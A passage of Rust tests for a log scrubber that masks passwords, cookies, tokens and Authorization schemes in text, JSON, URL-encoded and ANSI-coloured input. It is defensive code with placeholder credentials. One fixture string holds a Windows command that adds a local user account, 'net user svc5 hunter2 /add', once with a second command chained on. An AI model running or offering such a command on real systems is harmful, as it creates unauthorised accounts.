    for text in ["password\x1b=hunter2", "password\x1b[2\u{e9}=hunter2"] {
        assert_eq!(masked(text), text, "{text:?}");
    }
}

/// A terminal code around a scheme with no key before it, or inside its
/// credential, leaves the credential masked, and a code outside the
/// credential stays in the text.
#[test]
fn ansi_colour_sequences_around_a_scheme_with_no_key_do_not_hide_its_credential() {
    for (text, want) in [
        (
            "Bearer\x1b[0m secret123 next".to_owned(),
            format!("Bearer\x1b[0m {MASK} next"),
        ),
        (
            "\x1b[1mBearer\x1b[0m secret123 next".to_owned(),
            format!("\x1b[1mBearer\x1b[0m {MASK} next"),
        ),
        (
            "sent bearer \x1b[31msecret123\x1b[0m next".to_owned(),
            format!("sent bearer \x1b[31m{MASK}\x1b[0m next"),
        ),
        (
            "Bearer  \x1b[0m\t\x1b[2msec\x1b[1mret123\x1b[0m".to_owned(),
            format!("Bearer  \x1b[0m\t\x1b[2m{MASK}\x1b[0m"),
        ),
        (
            "Bearer\x1b[0m\u{3000}secret123".to_owned(),
            format!("Bearer\x1b[0m\u{3000}{MASK}"),
        ),
        (
            "X-Upstream: \x1b[31mBasic dXNlcjpwYXNz\x1b[0m".to_owned(),
            format!("X-Upstream: \x1b[31mBasic {MASK}\x1b[0m"),
        ),
        (
            "X-Upstream: Basic\x1b[0m dXNlcjpwYXNz".to_owned(),
            format!("X-Upstream: Basic\x1b[0m {MASK}"),
        ),
        (
            "X-Upstream: Digest\x1b[0m dXNlcjpwYXNz, next: 1".to_owned(),
            format!("X-Upstream: Digest\x1b[0m {MASK}, next: 1"),
        ),
        (
            "X-Upstream:\x1b[1mBasic\x1b[0m \x1b[32mdXNlcjpwYXNz\x1b[0m".to_owned(),
            format!("X-Upstream:\x1b[1mBasic\x1b[0m \x1b[32m{MASK}\x1b[0m"),
        ),
        (
            "X-Upstream: \u{a0}\x1b[1mNegotiate\x1b[0m\u{a0}YIIBhwYGKwYBBQUCoIIBezCC".to_owned(),
            format!("X-Upstream: \u{a0}\x1b[1mNegotiate\x1b[0m\u{a0}{MASK}"),
        ),
        (
            "X-Upstream: Basic dXNlcjpw\x1b[1mYXNz\x1b[0m end".to_owned(),
            format!("X-Upstream: Basic {MASK}\x1b[0m end"),
        ),
        // An erase is a code as a colour is, and grep's reset stays outside the mask.
        (
            "Bearer\x1b[2K secret123".to_owned(),
            format!("Bearer\x1b[2K {MASK}"),
        ),
        (
            "Bearer \x1b[01;31m\x1b[Ksecret123\x1b[m\x1b[K next".to_owned(),
            format!("Bearer \x1b[01;31m\x1b[K{MASK}\x1b[m\x1b[K next"),
        ),
        (
            "X-Upstream: Basic \x1b[01;31m\x1b[KdXNlcjpwYXNz\x1b[m\x1b[K".to_owned(),
            format!("X-Upstream: Basic \x1b[01;31m\x1b[K{MASK}\x1b[m\x1b[K"),
        ),
        // A JSON-escaped ESC opens a code as a raw one does.
        (
            r#"{"msg":"Bearer\u001b[0m secret123"}"#.to_owned(),
            format!(r#"{{"msg":"Bearer\u001b[0m {MASK}"}}"#),
        ),
        (
            r#"{"msg":"X-Upstream: Basic\u001B[0m dXNlcjpwYXNz"}"#.to_owned(),
            format!(r#"{{"msg":"X-Upstream: Basic\u001B[0m {MASK}"}}"#),
        ),
        (
            r#"{"msg":"X-Upstream: \u001b[31mBasic dXNlcjpwYXNz\u001b[0m"}"#.to_owned(),
            format!(r#"{{"msg":"X-Upstream: \u001b[31mBasic {MASK}\u001b[0m"}}"#),
        ),
    ] {
        let out = masked(&text);
        assert_eq!(out, want, "{text:?}");
        assert_eq!(masked(&out), out, "a second pass: {text:?}");
    }
    // A scheme a terminal code alone sets apart from the next word prints as one word with it.
    for text in [
        "Bearer\x1b[0msecret123",
        "X-Upstream: Basic\x1b[0mdXNlcjpwYXNz",
        "Plan: \x1b[1mBasic\x1b[0m tier",
        r#"{"msg":"Bearer\u001b[0msecret123"}"#,
        "Bearer\x1b[0",
        "X-Upstream: \x1b[31mBasic",
        "X-Upstream: \x1b[",
    ] {
        assert_eq!(masked(text), text, "{text:?}");
    }
}

/// A term with no letter or digit can't be spelt by any name, so it is an error.
#[test]
fn a_term_no_name_could_spell_is_a_build_error() {
    for term in ["", " ", "--", "_", "\u{200b}", "\u{301}"] {
        let err = CredentialMatcher::new(["tenant", term]).unwrap_err();
        assert!(
            matches!(&err, ScrubError::CredentialTerm { term: t } if t == term),
            "{term:?}: {err:?}"
        );
        assert!(err.to_string().contains("no letter or digit"), "{term:?}");
    }
    // Every default term spells something.
    let mut buf = String::new();
    for term in SENSITIVE_FIELDS {
        assert!(!spelled(term, &mut buf).is_empty(), "{term}");
    }
}

/// A term is compared as a name is, case folded, in any script.
#[test]
fn a_term_in_any_script_matches_as_a_name_does() {
    let matcher = CredentialMatcher::new([
        "\u{43f}\u{430}\u{440}\u{43e}\u{43b}\u{44c}",
        "\u{5bc6}\u{7801}",
        "geheim",
        "\u{3b2}\u{3ad}\u{3b2}\u{3b1}\u{3b9}\u{3bf}",
    ])
    .unwrap();
    for name in [
        "\u{43f}\u{430}\u{440}\u{43e}\u{43b}\u{44c}",
        "\u{41f}\u{410}\u{420}\u{41e}\u{41b}\u{42c}",
        "db_\u{43f}\u{430}\u{440}\u{43e}\u{43b}\u{44c}",
        "\u{5bc6}\u{7801}",
        "Geheim",
        "GEHEIM",
        "x-geheim",
    ] {
        assert!(matcher.matches(name, ""), "{name:?}");
        let line = format!("{name}=hunter2Zx9 end");
        assert_eq!(
            mask_text(&line, &matcher, MASK),
            format!("{name}={MASK} end"),
            "{name:?}"
        );
    }
    assert!(!matcher.matches("password", ""));
    // A combining mark ends a word in a term and a name alike.
    let id = CredentialMatcher::new(["i\u{307}d"]).unwrap();
    for name in ["id", "ID", "i\u{307}d"] {
        assert!(id.matches(name, ""), "{name:?}");
    }
    assert!(!id.matches("idx", ""));
}

/// A plain text is ASCII with no `\` and no ESC, at any length and place of the odd byte.
#[test]
fn plain_text_is_ascii_with_no_backslash_or_escape() {
    let naive = |text: &[u8]| text.iter().all(|&b| b < 0x80 && b != b'\\' && b != 0x1b);
    for len in 0..=130 {
        let clean = vec![b'a'; len];
        assert!(is_plain(&clean), "{len}");
        for at in 0..len {
            for odd in [
                0, b' ', 0x1a, 0x1b, 0x1c, b'[', b'\\', b']', 0x7f, 0x80, 0xc3, 0xff,
            ] {
                let mut text = clean.clone();
                text[at] = odd;
                assert_eq!(is_plain(&text), naive(&text), "{len} {at} {odd:#x}");
            }
        }
    }
}

/// Whether a name may spell a term reads the same with or without the caller's word that it is plain.
#[test]
fn a_name_that_may_spell_a_term_reads_the_same_when_told_it_is_plain() {
    let matcher = CredentialMatcher::default_terms();
    for name in [
        "ts",
        "level",
        "attr_17",
        "api_token",
        "PGPASSWORD",
        "x-api-key",
        "pass word",
        "a very long name that goes on for well past the length a vector scan reads in one go",
        "a very long name that goes on for well past the length a vector scan reads: password",
    ] {
        assert_eq!(
            matcher.may_name_in(name, false),
            matcher.may_name_in(name, true),
            "{name}"
        );
    }
}

/// A word that only starts like a term doesn't make a name, so text holding none whole is ruled out.
#[test]
fn text_with_a_word_that_starts_like_a_term_is_ruled_out() {
    let matcher = CredentialMatcher::default_terms();
    for (text, may) in [
        ("user", false),
        ("net user svc5 hunter2 /add", false),
        ("dfe_receiver::sink", false),
        ("the recovery of a room, an administrator", false),
        ("rec", false),
        ("userpw=x", true),
        ("user_pw: x", true),
        ("recovery_code=x", true),
        ("RecoveryCode: x", true),
        ("net user svc5 hunter2 /add && echo adminpwd=x", true),
        (
            "a very long line that goes on past the length read one byte at a time, then userpw=x",
            true,
        ),
        (
            "a very long line that goes on past the length read one byte at a time, then user=x",
            false,
        ),
    ] {
        for plain in [false, true] {
            assert_eq!(
                matcher.may_name_in(text, plain),
                may,
                "{text:?} plain={plain}"
            );
            assert_eq!(
                matcher.may_name_in_text(text, plain),
                may,
                "{text:?} plain={plain}"
            );
        }
    }
}

/// Plain text is read for a term only as far as a pair's name can sit, and masks as it does read whole.
#[test]
fn a_name_far_past_the_last_separator_still_masks_its_value() {
    let far = "the account a nightly job signs in to the reporting database with, its password";
    for text in [
        format!(r#"value="hunter2xyz"; name="{far}""#),
        format!(r#"value="hunter2xyz"; name = "{far}""#),
        format!(r#"value="hunter2xyz", FIELD='{far}'"#),
        format!(r#"value="hunter2xyz"; name="note: {far}""#),
        format!("value%3Dhunter2xyz&name%3D{}", far.replace(' ', "_")),
        format!("password=hunter2xyz {far}"),
        format!("password: hunter2xyz\n{far}"),
    ] {
        let out = masked_plain(&text);
        assert_eq!(out, masked(&text));
        assert!(!out.contains("hunter2xyz"), "{out}");
    }
}

/// `text` masked as the plain text it is.
fn masked_plain(text: &str) -> String {
    assert!(is_plain(text.as_bytes()), "{text}");
    let mut plain = Spellings::default();
    plain.set_plain(true);
    let matcher = CredentialMatcher::default_terms();
    mask_text_with(text, matcher, MASK, &mut plain)
        .0
        .into_owned()
}

/// A gap of any length before the `=` of a `name=` hides no name after it.
#[test]
fn a_name_after_any_gap_still_masks_its_value() {
    let far = "a".repeat(64);
    for word in super::super::NAME_WORDS.map(|word| std::str::from_utf8(word).unwrap()) {
        assert_eq!(super::super::role_of(word), Role::Name);
        for blank in [" ", "\t"] {
            for gap in 0..=130 {
                let gap = blank.repeat(gap);
                let text = format!(r#"value="hunter2xyz"; {word}{gap}="{far}password""#);
                let out = masked_plain(&text);
                assert_eq!(out, masked(&text));
                assert!(!out.contains("hunter2xyz"), "{text}");
            }
        }
    }
}

/// A pair written with colons gives its value no name, read whole or not.
#[test]
fn a_name_and_value_written_with_colons_are_no_pair() {
    let far = "a".repeat(64);
    for text in [
        format!("value: hunter2xyz, name: {far}password"),
        format!("name: {far}password, value: hunter2xyz"),
        format!(r#"value: "hunter2xyz"; name: "{far}password""#),
        format!(r#"x=1 value: "hunter2xyz"; name: "{far}password""#),
    ] {
        assert_eq!(masked(&text), text);
        assert_eq!(masked_plain(&text), text);
    }
}

/// Pieces of plain pairs, their gaps and what sits between them.
const PAIR_PIECES: [&str; 32] = [
    "name",
    "Key",
    "field",
    "HEADER",
    "value",
    "val",
    "xname",
    "=",
    "=",
    "=",
    "=",
    ":",
    ": ",
    " ",
    " ",
    "\t",
    "\"",
    "\"",
    "\"",
    "'",
    ";",
    ",",
    "&",
    "%3D",
    "=>",
    "==",
    "hunter2xyz",
    "password",
    "api key",
    "\n",
    "[",
    "]",
];

proptest::proptest! {
    #![proptest_config(proptest::prelude::ProptestConfig::with_cases(20_000))]

    /// A plain text masks as it does with every byte read for a name.
    #[test]
    fn a_plain_text_masks_as_it_does_read_whole(
        parts in proptest::collection::vec(
            (proptest::sample::select(PAIR_PIECES.to_vec()), 1..3_usize), 1..24),
        long in proptest::collection::vec((0..24_usize, 0..130_usize), 0..4),
    ) {
        let mut parts: Vec<String> = parts.iter().map(|(s, n)| s.repeat(*n)).collect();
        for (at, n) in long {
            parts.insert(at % parts.len(), if n % 2 == 0 { " " } else { "a" }.repeat(n));
        }
        let text = parts.concat();
        proptest::prop_assert_eq!(masked_plain(&text), masked(&text));
    }
}

/// A key's `%5B` and `%5D` are read as the brackets they encode, so a term can be spelled from
/// letters the encoding sits between, and the text layer's gate lets the text through.
#[test]
fn an_encoded_bracket_splits_a_term_the_text_layer_still_reads() {
    let matcher = CredentialMatcher::default_terms();
    for text in [
        "api%5Bkey%5D=hunter2",
        "a=1&session%5bid%5d=hunter2",
        "a very long line that goes on past the length read one byte at a time, then api%5Bkey%5D=x",
    ] {
        assert!(!matcher.may_name_in(text, true), "{text:?}");
        assert!(matcher.may_name_in_text(text, true), "{text:?}");
    }
    assert!(!matcher.may_name_in_text("50%25 of 5B=x", true));
}

/// A `%5B` or `%5D` that splits a term inside its first two bytes leaves the term no prefix in the
/// raw letters, and the value still masks.
#[test]
fn an_encoded_bracket_inside_a_terms_first_bytes_still_masks_its_value() {
    let matcher = CredentialMatcher::default_terms();
    for (text, want) in [
        (
            "x%5Bfunctions_key%5D=hunter2",
            "x%5Bfunctions_key%5D=[REDACTED]",
        ),
        ("pa%5Bssword%5D=hunter2", "pa%5Bssword%5D=[REDACTED]"),
        ("a%5Bpi_key%5D=hunter2", "a%5Bpi_key%5D=[REDACTED]"),
        ("p%5Bw%5D=hunter2", "p%5Bw%5D=[REDACTED]"),
        ("pa%5bssword%5d=hunter2", "pa%5bssword%5d=[REDACTED]"),
        ("x[functions_key]=hunter2", "x[functions_key]=[REDACTED]"),
        ("p[w]=hunter2", "p[w]=[REDACTED]"),
        (
            "caf\u{e9} p%5Bw%5D=hunter2",
            "caf\u{e9} p%5Bw%5D=[REDACTED]",
        ),
    ] {
        assert_eq!(masked(text), want, "{text:?}");
        assert!(matcher.may_name_in_text(text, false), "{text:?}");
    }
    for text in [
        r#"name="a\tb"; value="hunter2""#,
        r#"{"a":"line one\nline two","b":"c\td"}"#,
        r"C:\temp\new\bin\file.txt opened",
    ] {
        assert!(!matcher.may_name_in_text(text, false), "{text:?}");
    }
}

/// ASCII text with a backslash is ruled out only when its lower-cased letters and digits hold no term.
#[test]
fn ascii_text_with_a_backslash_is_read_where_its_letters_hold_a_term() {
    let matcher = CredentialMatcher::default_terms();
    for text in [
        r"C:\Users\bob\AppData\Local\cache.db",
        r"C:\ProgramData\Vault\PASSWORD.txt",
        r"\\srv\share\api_token",
        r"D:\logs\app\2026-12-13.log opened for read",
        r"a\tb\nc\x41",
        r"C:\secrets\",
        r"C:\Users\Public\config\client.ini opened by user",
        r"C:\temp\new name=x",
        r#"{"msg":"user said \"hi\" in the account section, client config record header"}"#,
        r#"{"msg":"name=\"sec\\tret\"; value=\"x\""}"#,
    ] {
        let spelt: String = text
            .chars()
            .filter(|c| c.is_alphanumeric())
            .flat_map(char::to_lowercase)
            .collect();
        let want = matcher
            .terms
            .iter()
            .any(|term| spelt.contains(term.as_str()));
        assert_eq!(matcher.may_name_in(text, false), want, "{text}");
    }
}

/// A line the text layer reads, the key and value a field would hold for it,
/// and the secret neither may leave: `(text, key, value, secret)`.
const TEXT_AND_FIELD: &[(&str, &str, &str, &str)] = &[
    (
        "Cookie: theme=dark; PHPSESSID=q8f3k2l9m1n4b7v6",
        "Cookie",
        "theme=dark; PHPSESSID=q8f3k2l9m1n4b7v6",
        "q8f3k2l9m1n4b7v6",
    ),
    (
        "Cookie: lang=en; connect.sid=s%3Aq8f3k2l9m1n4b7v6",
        "Cookie",
        "lang=en; connect.sid=s%3Aq8f3k2l9m1n4b7v6",
        "q8f3k2l9m1n4b7v6",
    ),
    (
        "cookie: a=1; laravel_session=q8f3k2l9m1n4b7v6",
        "cookie",
        "a=1; laravel_session=q8f3k2l9m1n4b7v6",
        "q8f3k2l9m1n4b7v6",
    ),
    (
        "Set-Cookie: theme=dark; sid=q8f3k2l9m1n4b7v6; Path=/; HttpOnly",
        "Set-Cookie",
        "theme=dark; sid=q8f3k2l9m1n4b7v6; Path=/; HttpOnly",
        "q8f3k2l9m1n4b7v6",
    ),
    (
        r#"Cookie: sid=1; token="q8f3k2l9m1n4b7v6""#,
        "Cookie",
        r#"sid=1; token="q8f3k2l9m1n4b7v6""#,
        "q8f3k2l9m1n4b7v6",
    ),
    (
        r#"Cookie: a="1"; sid="q8f3k2l9m1n4b7v6"; theme=dark"#,
        "Cookie",
        r#"a="1"; sid="q8f3k2l9m1n4b7v6"; theme=dark"#,
        "q8f3k2l9m1n4b7v6",
    ),
    (
        r#"{"h":"Cookie: sid=1; token=\"q8f3k2l9m1n4b7v6\"; b=2"}"#,
        "Cookie",
        r#"sid=1; token="q8f3k2l9m1n4b7v6"; b=2"#,
        "q8f3k2l9m1n4b7v6",
    ),
    (
        "user[password][confirm]=hunter2Zx9&x=1",
        "user[password][confirm]",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        "user%5Bpassword%5D%5Bconfirm%5D=hunter2Zx9&x=1",
        "user[password][confirm]",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        "user[password]=hunter2Zx9&user[email]=x",
        "user[password]",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        "user%5Bpassword%5D=hunter2Zx9&x=1",
        "user[password]",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        "password[]=hunter2Zx9",
        "password[]",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        "Array ( [password] => hunter2Zx9 )",
        "[password]",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        r#"{"user[password]":"hunter2Zx9"}"#,
        "user[password]",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        "params['password'] = 'hunter2Zx9'",
        "password",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        r#"{"msg":"{\"password\":\"hunter2Zx9\"}"}"#,
        "password",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        r#"msg="{\"password\":\"hunter2Zx9\"}""#,
        "password",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        "Authori\u{200b}zation: Custom s3cr3tCredXyz",
        "Authori\u{200b}zation",
        "Custom s3cr3tCredXyz",
        "s3cr3tCredXyz",
    ),
    (
        "X-Auth: Custom s3cr3tCredXyz",
        "X-Auth",
        "Custom s3cr3tCredXyz",
        "s3cr3tCredXyz",
    ),
    (
        "Proxy Authentication: Custom s3cr3tCredXyz",
        "Proxy Authentication",
        "Custom s3cr3tCredXyz",
        "s3cr3tCredXyz",
    ),
    (
        "x_auth=Custom s3cr3tCredXyz",
        "x_auth",
        "Custom s3cr3tCredXyz",
        "s3cr3tCredXyz",
    ),
    (
        "proxy-authentication=Custom s3cr3tCredXyz",
        "proxy-authentication",
        "Custom s3cr3tCredXyz",
        "s3cr3tCredXyz",
    ),
    (
        "curl --authorization Custom s3cr3tCredXyz",
        "authorization",
        "Custom s3cr3tCredXyz",
        "s3cr3tCredXyz",
    ),
    ("API Key: hunter2Zx9", "API Key", "hunter2Zx9", "hunter2Zx9"),
    (
        "Encryption Key: hunter2Zx9",
        "Encryption Key",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        "Session ID: q8f3k2l9m1n4b7v6",
        "Session ID",
        "q8f3k2l9m1n4b7v6",
        "q8f3k2l9m1n4b7v6",
    ),
    (
        "--password hunter2Zx9",
        "password",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        "run -api-key hunter2Zx9 --verbose",
        "api-key",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        "Authentication: Basic dXNlcjpodW50ZXIyWng5",
        "Authentication",
        "Basic dXNlcjpodW50ZXIyWng5",
        "dXNlcjpodW50ZXIyWng5",
    ),
    (
        "pass\u{fffd}word=hunter2Zx9",
        "pass\u{fffd}word",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        r#"{"cmd": "run --password hunter2Zx9" , "x": 1}"#,
        "password",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        r#"{"h": "Cookie: sid=1; token=\"q8f3k2l9m1n4b7v6\"" , "x": 1}"#,
        "Cookie",
        r#"sid=1; token="q8f3k2l9m1n4b7v6""#,
        "q8f3k2l9m1n4b7v6",
    ),
    (
        r#"{"cmd":"run --cmd \"--password hunter2Zx9\"","x":1}"#,
        "password",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        r#"run --cmd "--password hunter2Zx9" next"#,
        "password",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        r#"run -e "token=hunter2Zx9" next"#,
        "token",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
    (
        "msg='run --password hunter2Zx9' next=1",
        "password",
        "hunter2Zx9",
        "hunter2Zx9",
    ),
];

/// Whether `out`, the scrub of the JSON object `text`, parses and keeps every
/// member whose value doesn't hold `secret` as it was.
fn json_kept(text: &str, out: &str, secret: &str) -> bool {
    let (Ok(serde_json::Value::Object(before)), Ok(serde_json::Value::Object(after))) = (
        serde_json::from_str::<serde_json::Value>(text),
        serde_json::from_str::<serde_json::Value>(out),
    ) else {
        return false;
    };
    before.keys().eq(after.keys())
        && before
            .iter()
            .all(|(key, value)| value.to_string().contains(secret) || after[key] == *value)
}

/// Names holding a password word as a whole word, each a credential.
const PASSWORD_WORD_NAMES: [&str; 10] = [
    "password_confirmation",
    "passwordConfirm",
    "password_new",
    "password_plaintext",
    "new_password_hash",
    "pw",
    "user_pw",
    "pwHash",
    "pw_confirm",
    "PASSPHRASE_OLD",
];

/// Names a password word sits in part-way, or that are about the password,
/// none a credential.
const NOT_PASSWORD_WORD_NAMES: [&str; 11] = [
    "passport",
    "compass",
    "pwm",
    "upward",
    "PasswordLastSet",
    "password_policy",
    "password_min_length",
    "pw_expires_at",
    "passwordFile",
    "passwordProtected",
    "password-env",
];

/// Names holding `authorization` or `authorisation` as a whole word, or an
/// `auth` word before `header`, each a credential that reads as an
/// authorization header.
const AUTHORIZATION_WORD_NAMES: [&str; 9] = [
    "authorization_header",
    "AuthorizationHeader",
    "Authorisation",
    "x_authorisation_value",
    "proxy-authorization-token",
    "authorization_code",
    "auth.header",
    "AuthHeader",
    "x-auth-headers",
];

/// Names `authorization` sits in part-way, or that are about it, none a
/// credential.
/// The last four are from audit logs in the corpus.
const NOT_AUTHORIZATION_WORD_NAMES: [&str; 12] = [
    "authorized",
    "unauthorized",
    "authorization_status",
    "authorization_type",
    "authorization_endpoint",
    "AuthorisationUrl",
    "header",
    "content_header",
    "authorizationInfo",
    "authorization.k8s.io/decision",
    "authorisation_id",
    "Auth.Authorization-Sources",
];

/// A scheme no list holds and its credentials, masked whole after an
/// authorization word in the text and field paths.
#[test]
fn authorization_words_mask_as_whole_words() {
    let s = crate::sub::scrub::scrub::Scrubber::bundled().unwrap();
    let (mut scratch, mut report) = (s.scratch(), s.report());
    let mut left = Vec::new();
    for name in AUTHORIZATION_WORD_NAMES {
        for text in [
            format!("{name}: Custom x7Kq2Zp9"),
            format!("{name}=Custom x7Kq2Zp9"),
        ] {
            let out = s
                .scrub_text_with(text.as_bytes(), &mut scratch, &mut report)
                .map_or_else(|| text.clone(), |b| String::from_utf8(b).unwrap());
            if out.contains("x7Kq2Zp9") || out.contains("Custom") {
                left.push(format!("text {text:?} -> {out:?}"));
            }
        }
        let field = s
            .scrub_field_with(&[name], b"Custom x7Kq2Zp9", &mut scratch, &mut report)
            .map_or_else(
                || "Custom x7Kq2Zp9".to_owned(),
                |b| String::from_utf8(b).unwrap(),
            );
        if field.contains("x7Kq2Zp9") {
            left.push(format!("field [{name:?}] -> {field:?}"));
        }
    }
    for name in NOT_AUTHORIZATION_WORD_NAMES {
        let text = format!("{name}=pending");
        let out = s.scrub_text_with(text.as_bytes(), &mut scratch, &mut report);
        let field = s.scrub_field_with(&[name], b"pending", &mut scratch, &mut report);
        if out.is_some() || field.is_some() || is_credential_name(name, "") {
            left.push(format!("not a credential: {name}"));
        }
    }
    assert!(left.is_empty(), "{left:#?}");
}

/// A scheme and a credential mask after any header key and as any field's
/// whole value. An outcome word after an `auth` key stays.
#[test]
fn a_scheme_and_credential_mask_after_any_header_key() {
    let s = crate::sub::scrub::scrub::Scrubber::bundled().unwrap();
    let (mut scratch, mut report) = (s.scratch(), s.report());
    let mut left = Vec::new();
    let mut text = |text: &str| {
        s.scrub_text_with(text.as_bytes(), &mut scratch, &mut report)
            .map_or_else(|| text.to_owned(), |b| String::from_utf8(b).unwrap())
    };
    for (line, secret) in [
        (
            "X-Upstream: Basic dXNlcjpodW50ZXIyWng5",
            "dXNlcjpodW50ZXIyWng5",
        ),
        (
            "Authentication: Basic dXNlcjpodW50ZXIyWng5",
            "dXNlcjpodW50ZXIyWng5",
        ),
        (
            "proxy: Negotiate YIIBhwYGKwYBBQUCoIIBezCC",
            "YIIBhwYGKwYBBQUCoIIBezCC",
        ),
        (
            "hdr: NTLM TlRMTVNTUAABAAAAB4II, next: 1",
            "TlRMTVNTUAABAAAAB4II",
        ),
        ("Authentication: hunter2Zx9 :: User", "hunter2Zx9"),
        ("password=failed", "failed"),
        ("Bearer\x1b[0m secret123", "secret123"),
        (
            "X-Upstream: \x1b[31mBasic dXNlcjpwYXNz\x1b[0m",
            "dXNlcjpwYXNz",
        ),
        ("X-Upstream: Basic\x1b[0m dXNlcjpwYXNz", "dXNlcjpwYXNz"),
    ] {
        let out = text(line);
        if out.contains(secret) {
            left.push(format!("text {line:?} -> {out:?}"));
        }
    }
    for line in [
        "Plan: Basic tier",
        "Mode: Digest only",
        "Note: Token required",
        "Status: Basic AUTHENTICATION",
        "Server: Negotiate 12345678",
        "Authentication: SUCCEEDED :: User Name: simon :: Viewer Address: 192.168.5.247 :: Type: DH",
        "Authentication: FAILED :: User Name: sdfsdfs () mro :: Viewer Address: 192.168.5.247",
        "auth=Denied",
    ] {
        let out = text(line);
        if out != line {
            left.push(format!("kept {line:?} -> {out:?}"));
        }
    }
    let mut field = |name: &str, value: &str| {
        s.scrub_field_with(&[name], value.as_bytes(), &mut scratch, &mut report)
            .map_or_else(|| value.to_owned(), |b| String::from_utf8(b).unwrap())
    };
    let out = field("upstream", "Basic dXNlcjpodW50ZXIyWng5");
    if out.contains("dXNlcjpodW50ZXIyWng5") {
        left.push(format!("field upstream -> {out:?}"));
    }
    for (name, value) in [("plan", "Basic tier"), ("mode", "Digest Ab")] {
        let out = field(name, value);
        if out != value {
            left.push(format!("kept field {name} {value:?} -> {out:?}"));
        }
    }
    assert!(left.is_empty(), "{left:#?}");
}

/// The text layer masks every secret a field under the same key masks, and
/// an invalid byte inside a key holds it together as a zero-width one does.
#[test]
fn text_masks_what_the_field_path_masks_under_the_same_key() {
    let s = crate::sub::scrub::scrub::Scrubber::bundled().unwrap();
    let (mut scratch, mut report) = (s.scratch(), s.report());
    let mut left = Vec::new();
    let named: Vec<(String, &str)> = PASSWORD_WORD_NAMES
        .iter()
        .map(|name| (format!("{name}=hunter2Zx9"), *name))
        .collect();
    let named = named
        .iter()
        .map(|(text, name)| (text.as_str(), *name, "hunter2Zx9", "hunter2Zx9"));
    for (text, key, value, secret) in TEXT_AND_FIELD.iter().copied().chain(named) {
        let out = s
            .scrub_text_with(text.as_bytes(), &mut scratch, &mut report)
            .map_or_else(|| text.to_owned(), |b| String::from_utf8(b).unwrap());
        if out.contains(secret) || (text.starts_with('{') && !json_kept(text, &out, secret)) {
            left.push(format!("text {text:?} -> {out:?}"));
        }
        let field = s
            .scrub_field_with(&[key], value.as_bytes(), &mut scratch, &mut report)
            .map_or_else(|| value.to_owned(), |b| String::from_utf8(b).unwrap());
        if field.contains(secret) {
            left.push(format!("field [{key:?}] {value:?} -> {field:?}"));
        }
    }
    for bytes in [
        &b"pass\xffword=hunter2Zx9"[..],
        b"x pass\xff\xfeword: hunter2Zx9",
    ] {
        let out = s
            .scrub_text_with(bytes, &mut scratch, &mut report)
            .unwrap_or_else(|| bytes.to_vec());
        if out.windows(10).any(|w| w == b"hunter2Zx9") {
            left.push(format!("bytes {:?}", String::from_utf8_lossy(&out)));
        }
    }
    for name in NOT_PASSWORD_WORD_NAMES {
        let text = format!("{name}=2024-01-02");
        let out = s.scrub_text_with(text.as_bytes(), &mut scratch, &mut report);
        let field = s.scrub_field_with(&[name], b"2024-01-02", &mut scratch, &mut report);
        if out.is_some() || field.is_some() || is_credential_name(name, "") {
            left.push(format!("not a credential: {name}"));
        }
    }
    assert!(left.is_empty(), "{left:#?}");
}

/// What each new reading masks, and what it leaves.
#[test]
fn headers_brackets_escaped_keys_spaced_names_and_flags_mask_their_value_only() {
    let rows: Vec<(&str, String)> = vec![
        (
            "Cookie: a=1; sid=q8f3k2l9\nuser=bob",
            format!("Cookie: {MASK}\nuser=bob"),
        ),
        (
            "Cookie: a=1; sid=q8f3k2l9\r\nuser=bob",
            format!("Cookie: {MASK}\r\nuser=bob"),
        ),
        (
            r#"msg="Cookie: a=1; sid=q8f3k2l9" user=bob"#,
            format!(r#"msg="Cookie: {MASK}" user=bob"#),
        ),
        (
            "session_cookie=abc user=bob",
            format!("session_cookie={MASK} user=bob"),
        ),
        (
            "user[password]=hunter2&user[name]=x",
            format!("user[password]={MASK}&user[name]=x"),
        ),
        (
            "user%5Bpassword%5D=hunter2&x=1",
            format!("user%5Bpassword%5D={MASK}&x=1"),
        ),
        ("api[key]=hunter2&x=1", format!("api[key]={MASK}&x=1")),
        (
            "api%5Bkey%5D=hunter2&x=1",
            format!("api%5Bkey%5D={MASK}&x=1"),
        ),
        (
            "a=1&session%5bid%5d=hunter2",
            format!("a=1&session%5bid%5d={MASK}"),
        ),
        (
            r#"{"msg":"user said \"hi\" in the account section, client config record header"}"#,
            r#"{"msg":"user said \"hi\" in the account section, client config record header"}"#
                .to_owned(),
        ),
        (
            r"C:\Users\Public\config\client.ini opened by user",
            r"C:\Users\Public\config\client.ini opened by user".to_owned(),
        ),
        (
            "a[password][0]=hunter2 b=1",
            format!("a[password][0]={MASK} b=1"),
        ),
        ("items[0]=x keys[]=y", "items[0]=x keys[]=y".to_owned()),
        ("user[name]=bob", "user[name]=bob".to_owned()),
        ("user[email]=bob", format!("user[email]={MASK}")),
        ("[main]: started", "[main]: started".to_owned()),
        ("[password] => hunter2 )", format!("[password] => {MASK} )")),
        (
            r#"{"msg":"{\"password\":\"hunter2\",\"user\":\"bob\"}"}"#,
            format!(r#"{{"msg":"{{\"password\":\"{MASK}\",\"user\":\"bob\"}}"}}"#),
        ),
        (
            r#"{"msg":"{\"user\":\"bob\"}"}"#,
            r#"{"msg":"{\"user\":\"bob\"}"}"#.to_owned(),
        ),
        ("X-Auth: Custom s3cr3t end", format!("X-Auth: {MASK} end")),
        (
            "Authentication: Basic dXNlcjpw end",
            format!("Authentication: {MASK} end"),
        ),
        ("API Key: hunter2 end", format!("API Key: {MASK} end")),
        (
            "password: abc then API Key: def",
            format!("password: {MASK} then API Key: {MASK}"),
